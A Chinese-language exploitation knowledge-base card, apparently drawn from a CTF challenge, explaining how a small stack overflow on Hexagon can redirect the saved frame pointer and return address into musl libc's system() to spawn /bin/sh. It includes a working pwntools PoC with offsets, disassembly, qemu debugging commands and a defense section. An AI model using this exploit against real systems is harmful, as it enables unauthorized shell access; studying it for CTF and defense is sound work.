---
id: binary-pwn-stack-hexagon-system-fp-alias-onegadget
title: Hexagon 小栈溢出免栈迁移：控制保存的 FP 让 libc system 内部从 [fp-0x10] 取命令指针，返回地址跳 system 中段直接执行 /bin/sh -c /bin/sh（类 one-gadget）
type: scenario
domain: binary
path: binary/pwn/stack
technique: hexagon-fp-alias-system-argv-onegadget
tags:
- pwn
- hexagon
- qemu
- stack-overflow
- one-gadget
- frame-pointer
- ret2libc
- posix-spawn
- dsp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T17:47:16+08:00'
  notes: 已通读全文（无图片）。核对system反汇编序列、[fp-0x10]取命令指针、argv构造、posix_spawn(/bin/sh)、payload结构与stack+8使[fp-0x10]命中key槽、libc偏移均与原文一致；修正原文未支持的“栈地址固定”表述（原文EXP注明ubuntu22的qemu下栈地址可能变，地址靠log/-strace获得），libc基址固定表述保留；原文未展示该打法远端成功输出，confidence medium合理；affect_versions未填合适；已grep确认卡内无赛事名/远端地址。与既有hexagon栈迁移卡为不同手法
url: /docs/binary/pwn/stack/binary-pwn-stack-hexagon-system-fp-alias-onegadget/
draft: false
kb_aliases:
- Hexagon 类 one-gadget
- 帧指针别名取参
- system 内部 fp 相对取参序列
- posix_spawn argv 构造复用
- 无 pop 架构小栈利用
- fp-0x10 命令指针槽
---

## 一句话结论

Hexagon 没有 pop/push、常规 ROP 不可行，小栈场景下栈迁移操作成本很高；但其实可以不打迁移：libc 的 `system()` 用 `/bin/sh -c <cmd>` + `posix_spawn` 实现，其内部把「命令字符串指针」从 `[fp-0x10]`（`r0 = memw(fp + #var_10)`）取出后放进 argv 数组。只要栈溢出能覆盖保存的 FP 与 LR（外加 2 个字的填充），把 FP 设成让 `[fp-0x10]` 恰好命中一个可预先写入的栈槽（样本里是 `scanf("%d",&key)` 的 key 槽，直接输入 `/bin/sh` 地址），再把 LR 设为 libc 中该 argv 构造序列的起点（样本 `libcbase+0xBE7C0`，随 libc 版本变），返回后 `posix_spawn` 就执行 `/bin/sh -c /bin/sh` getshell——等效一发 one-gadget，12 字节有效溢出即可。

## 原理

- **Hexagon 取参约束**：Hexagon（QDSP6）通用寄存器无法用 `pop` 从栈直接加载，溢出数据只能落在内存；常规做法是栈迁移到可控区再用 `r0 = memw(fp+imm)` 一类 gadget 填参。栈容量小、可控输入次数少时迁移很难做。
- **复用目标函数自身的「取参序列」**：函数参数/局部均通过 `memw(fp + 立即数)` 访问。若同时控制保存的 FP（决定「函数从哪读参数」）与 LR（决定跳到哪条指令），就能借函数中段现成的指令序列，把它原本要从自己帧里取的值，换成攻击者布置在内存里的值——本质是「函数内部自带的 one-gadget」。
- **system 的内部实现**（原文反汇编样本）：`system()` 实际逻辑是 `/bin/sh -c <cmd>`：在 `libcbase+0xBE7C0` 起的一段代码里，先取若干 fp 相对槽位，随后 `{ r0 = memw(fp + #var_10) }` 把「命令指针」从 `[fp-0x10]` 读出并写入 argv 数组，argv 形如 `sh`、`-c`、`<命令指针>`、NULL，再 `call posix_spawn("/bin/sh", argv, ...)`。因此只要 `[fp-0x10]` 指向 `"/bin/sh"` 字符串，最终执行的就是 `/bin/sh -c /bin/sh`。
- **样本的栈布局巧合**：漏洞函数 `char vul_buf[8]; volatile int pad; volatile int key; scanf("%d", &key); read(0, vul_buf, 16);`——`key` 槽位于 `vul_buf` 下方 8 字节，而 `read` 的 16 字节能覆盖 `vul_buf` 之后保存的 FP（偏移 8）与 LR（偏移 12）。把保存的 FP 设为 `vul_buf+8`，则中段代码读的 `[fp-0x10]` 正好等于 `key` 槽：先让 `scanf` 把 libc 中 `"/bin/sh"` 的地址以十进制整数写进 key，再发送 16 字节溢出，返回地址即跳到 argv 构造序列。
- **为什么成立**：函数中段不校验调用约定与栈帧合法性，只要 `fp` 指向攻击者可布置的内存，就把攻击者数据当参数使用；且 `posix_spawn` 继承标准输入输出，spawn 出的 shell 直接落在攻击者连接上，即便原进程随后在 `waitpid` 等后续代码中崩溃也不影响已获得的 shell。
- **地址条件**：样本二进制无 PIE，libc 基址固定（原文注明 libc 地址不会变）；栈地址在部分环境（如 ubuntu22 的 qemu）可能变化，原文通过题目给出的 log 或 `-strace` 记录的 `read(0,<栈地址>,n)` 系统调用参数直接读出（样本还直接给了 log）。
- **版本相关性**：`libcbase+0xBE7C0` 与 `[fp-0x10]` 偏移均由具体 libc（样本为 musl-hexagon）决定，换 libc 版本需重新定位序列与核对偏移——原文也指出不同版本 libc 偏移可能不同。

## 触发条件

- Hexagon 架构 ELF 存在栈溢出，且溢出能覆盖保存的 FP 与 LR（样本只需 16 字节，12 字节有效数据）。
- libc 的 `system()` 实现包含「从 `[fp-0x10]` 取命令指针 + `/bin/sh -c` + `posix_spawn`」的序列（musl 系 libc 常见；其它实现需自行定位类似序列），其偏移已知。
- 程序中存在能预写命令指针到 `[fp-0x10]` 对应槽位的输入原语（样本用 `scanf("%d")` 写 key；也可为任意可控栈变量/任意地址写）。
- 栈与 libc 地址可知（二进制无 PIE、libc 基址固定；栈地址可经 log/`-strace` 读取，或存在信息泄露）。
- 无栈 canary / Hexagon 返回地址加密拦截（样本未启用）。

## 利用步骤

1. 运行与调试：`qemu-hexagon -L libc -d in_asm,exec,cpu,page,nochain -singlestep -dfilter <目标函数范围> -strace -D ./log ./main`；逐指令寄存器快照用 `-d cpu`，系统调用参数看 `-strace`。
2. 从 log 的 `read(0,<栈地址>,n)` 读出溢出缓冲区地址；libc 基址固定（原文注明 libc 地址不会变）或按泄漏计算。
3. 在 libc 中定位 `"/bin/sh"` 字符串；xref 到 `system`，找到 argv 构造序列里 `{ r0 = memw(fp + #var_10) }` 所在代码块的起点（样本 `libcbase+0xBE7C0`）。
4. 确定 FP 目标：让 `fp-0x10` 等于可预写的 4 字节槽（样本 `vul_buf+8-0x10 = key` 槽）；若布局不同，改造 FP 值或用其它输入槽。
5. 先通过程序接口把 `"/bin/sh"` 地址作为 32 位整数写入该槽（样本 `scanf("%d")`，输入十进制 `0x3FED19F7` 类值）。
6. 发送溢出：`p32(0)*2 + p32(fp_target) + p32(libcbase+seq)`（前 8 字节填满 `vul_buf`，随后为 saved FP/LR）。函数返回后跳到 system 中段，`posix_spawn` 执行 `/bin/sh -c /bin/sh`，交互得到 shell。
7. 若目标偏移与样本不同，以反汇编重新核对：确认所选序列起点之前没有对未布置槽位的致命长度校验/解引用。

## PoC

样本 payload 结构（地址为示例，须按目标 libc 与实际栈地址替换）：

```python
from pwn import *

stack     = 0x4080e9d8        # -strace 中 read(0,<addr>,n) 的参数（qemu 无 ASLR）
libc_base = 0x3FEC0000        # 样本 libc 基址固定
binsh     = libc_base + 0x119f7   # libc 中 "/bin/sh"
seq       = libc_base + 0xBE7C0   # system 内 argv 构造序列起点（含 [fp-0x10] 取参）

p.recv()
p.sendline(str(binsh).encode())   # scanf("%d") 把 /bin/sh 指针写进 [fp-0x10] 槽
payload = p32(0)*2 + p32(stack+8) + p32(seq)  # 填满 buf + 覆盖 saved FP/LR
p.send(payload)
p.interactive()                   # /bin/sh -c /bin/sh
```

关键反汇编特征（原文样本）：

```text
.text:000BE7C0  { r3 = memw(fp + #var_42C) }
...
.text:000BE7DC  { r0 = memw(fp + #var_10) }   ; 命令指针来自 [fp-0x10]
.text:000BE7E0  { memw(fp + #var_418) = r0 }  ; 写入 argv 数组
.text:000BE7E8  { memw(fp + #var_414) = r2 }  ; NULL 结尾
.text:000BE800  { r1 = add(pc, ##aBinSh@pcrel) }  ; "/bin/sh"
.text:000BE810  { call posix_spawn }
```

## 变体与关联

- 同架构的迁移打法：[[binary-pwn-stack-hexagon-qemu-fp-pivot-dealloc-return]]（`dealloc_return` 栈迁移 + `r0=memw(fp-8)` gadget → system）；本卡是其「小栈免迁移」演化——不再需要迁移目标缓冲区和多段布置，直接让函数自身的取参序列读攻击者槽位。另一条体系调用路线见 [[binary-pwn-rop-hexagon-dsp-trap0-two-stage-pivot]]（trap0 + 两级迁移 ORW）。
- 同思想（复用函数内部已有加载/取参序列当 one-gadget）的 x86 对照：[[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]（短溢出接 one_gadget）、libc one_gadget 系列卡（寄存器约束满足即可跳函数中段）。
- 无 pop/push 架构的通用替代：ARM32/MIPS 的栈迁移卡（`pop {r11,pc}` 同语义），Hexagon 对应物即「allocframe/dealloc_return + fp 相对取参」。
- 边界：`[fp-0x10]` 槽不可控（编译器布局/输入不可达）、libc 无该 argv 构造序列或偏移不符、开启 ASLR/PIE、栈 canary 或返回地址加密、`posix_spawn` 不可用时不成立。

## 检测与防御

- 防御：编译开启 PIE 与栈保护；Hexagon 场景启用返回地址加密/key 寄存器与 canary；对 `read`/`scanf` 等输入做长度与槽位约束，避免「输入缓冲区紧邻保存的 FP/LR」和「整型输入槽被 fp 相对寻址命中」；尽量减少对 `system` 一类包装函数的调用。
- 检测：返回地址落在 libc 函数中段而非函数入口/调用点；`dealloc_return` 恢复的 FP 指向输入缓冲区或栈外区域；进程异常 `posix_spawn`/`execve("/bin/sh")`；qemu 模拟环境日志中栈/libc 地址跨运行不变（一旦影响真实设备即高风险）。
- 发布建议：测试/题目环境也应保持 ASLR 开启或对地址做随机化，避免此类「固定栈地址 + 固定 libc + 中段跳转」的组合直接成立。
